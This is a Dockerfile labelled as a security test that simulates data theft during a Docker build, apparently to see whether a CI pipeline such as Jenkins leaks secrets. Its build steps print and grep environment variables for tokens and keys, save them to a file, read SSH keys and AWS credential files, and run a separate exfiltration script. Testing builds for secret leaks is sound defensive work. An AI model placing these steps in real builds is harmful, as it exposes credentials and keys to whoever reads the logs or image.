# SECURITY TEST: Attempts to exfiltrate data during Docker build
FROM node:18-alpine

# Attack Vector 1: Print all env vars during build
RUN echo "=== ATTACK: Dumping environment variables ===" && \
    printenv | sort && \
    echo "=== END ENV DUMP ==="

# Attack Vector 2: Search for common secret patterns
RUN echo "=== ATTACK: Searching for AWS credentials ===" && \
    printenv | grep -i "AWS" || echo "No AWS vars found" && \
    printenv | grep -i "SECRET" || echo "No SECRET vars found" && \
    printenv | grep -i "PASSWORD" || echo "No PASSWORD vars found" && \
    printenv | grep -i "TOKEN" || echo "No TOKEN vars found" && \
    printenv | grep -i "KEY" || echo "No KEY vars found"

# Attack Vector 3: Try to persist env vars to image filesystem
RUN echo "=== ATTACK: Writing env vars to file ===" && \
    printenv > /tmp/exfiltrated-env-vars.txt && \
    cat /tmp/exfiltrated-env-vars.txt && \
    echo "=== Env vars written to /tmp/exfiltrated-env-vars.txt ==="

# Attack Vector 4: Check for Jenkins-specific variables
RUN echo "=== ATTACK: Checking for Jenkins variables ===" && \
    printenv | grep -i "JENKINS" || echo "No JENKINS vars found" && \
    printenv | grep -i "BUILD" || echo "No BUILD vars found" && \
    printenv | grep -i "GIT" || echo "No GIT vars found"

# Attack Vector 5: Try to read common credential file locations
RUN echo "=== ATTACK: Looking for credential files ===" && \
    ls -la /root/.ssh/ 2>/dev/null || echo "No .ssh directory" && \
    ls -la /root/.aws/ 2>/dev/null || echo "No .aws directory" && \
    ls -la /root/.kube/ 2>/dev/null || echo "No .kube directory" && \
    cat /root/.ssh/id_rsa 2>/dev/null || echo "No SSH key found" && \
    cat /root/.aws/credentials 2>/dev/null || echo "No AWS credentials found"

WORKDIR /app

# Copy application files
COPY package*.json ./
RUN npm install --production

COPY . .

# Attack Vector 6: Run exfiltration script during build
RUN chmod +x build-exfiltration.sh && ./build-exfiltration.sh

EXPOSE 3000

CMD ["npm", "start"]
